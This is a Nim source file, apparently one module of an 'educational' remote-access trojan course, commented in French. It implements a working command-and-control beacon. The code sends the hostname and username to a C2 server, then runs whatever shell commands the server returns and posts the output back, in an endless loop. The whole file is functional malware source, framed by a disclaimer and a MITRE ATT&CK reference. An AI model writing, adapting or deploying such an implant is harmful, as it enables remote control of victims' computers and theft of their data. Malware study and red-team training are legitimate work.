# ============================================================================
# MODULE 4 : SIMPLE C2 BEACON
# ============================================================================
# Description : Communication basique avec un serveur C2
# Difficulté  : ⭐⭐⭐⭐ Avancé
# Prérequis   : Serveur C2 actif (voir server/c2_server.py)
# Technique   : MITRE ATT&CK T1071 (Application Layer Protocol)
# ============================================================================

import httpclient, os, osproc, times, strutils, json

# ----------------------------------------------------------------------------
# CONFIGURATION
# ----------------------------------------------------------------------------
const
  C2_URL = "http://192.168.64.1:8080"  # Modifier selon votre IP
  BEACON_INTERVAL = 10  # Secondes entre chaque beacon
  AGENT_ID = "AGENT-" & $now().toUnix()

# ----------------------------------------------------------------------------
# FONCTION : Collecter infos système
# ----------------------------------------------------------------------------
proc gatherSystemInfo(): JsonNode =
  ## Collecte des informations à envoyer au C2
  
  result = %* {
    "agent_id": AGENT_ID,
    "hostname": execProcess("hostname").strip(),
    "username": getEnv("USERNAME"),
    "os": hostOS,
    "timestamp": $now()
  }

# ----------------------------------------------------------------------------
# FONCTION : Envoyer beacon au C2
# ----------------------------------------------------------------------------
proc sendBeacon(): string =
  ## Envoie un beacon et récupère les commandes
  
  let client = newHttpClient()
  client.headers = newHttpHeaders({"Content-Type": "application/json"})
  
  try:
    let info = gatherSystemInfo()
    let response = client.postContent(C2_URL & "/beacon", $info)
    return response
  except Exception as e:
    echo "[-] Beacon failed: ", e.msg
    return "sleep"

# ----------------------------------------------------------------------------
# FONCTION : Exécuter commande reçue
# ----------------------------------------------------------------------------
proc executeCommand(cmd: string): string =
  ## Exécute une commande shell et retourne le résultat
  
  if cmd == "sleep" or cmd.strip().len == 0:
    return ""
  
  echo "[*] Executing: ", cmd
  
  try:
    let output = execProcess(cmd)
    return output
  except Exception as e:
    return "Error: " & e.msg

# ----------------------------------------------------------------------------
# FONCTION : Envoyer résultat au C2
# ----------------------------------------------------------------------------
proc sendResult(output: string) =
  ## Envoie le résultat d'une commande au C2
  
  if output.len == 0:
    return
  
  let client = newHttpClient()
  let data = %* {
    "agent_id": AGENT_ID,
    "output": output,
    "timestamp": $now()
  }
  
  try:
    discard client.postContent(C2_URL & "/result", $data)
  except:
    discard

# ============================================================================
# MAIN : Boucle C2
# ============================================================================
when isMainModule:
  echo "\n" & "=" .repeat(60)
  echo "  NIMRAT - C2 Beacon Module"
  echo "  Educational purposes only - v1.0"
  echo "=" .repeat(60) & "\n"
  
  echo "[+] Agent ID: ", AGENT_ID
  echo "[+] C2 Server: ", C2_URL
  echo "[+] Beacon Interval: ", BEACON_INTERVAL, "s"
  echo "[*] Starting beacon loop..."
  echo ""
  
  # Boucle infinie
  var beaconCount = 0
  
  while true:
    beaconCount += 1
    echo "[", $now(), "] Beacon #", beaconCount
    
    # Envoyer beacon et recevoir commande
    let command = sendBeacon()
    
    # Exécuter la commande
    if command != "sleep":
      let output = executeCommand(command)
      sendResult(output)
    
    # Attendre avant le prochain beacon
    sleep(BEACON_INTERVAL * 1000)
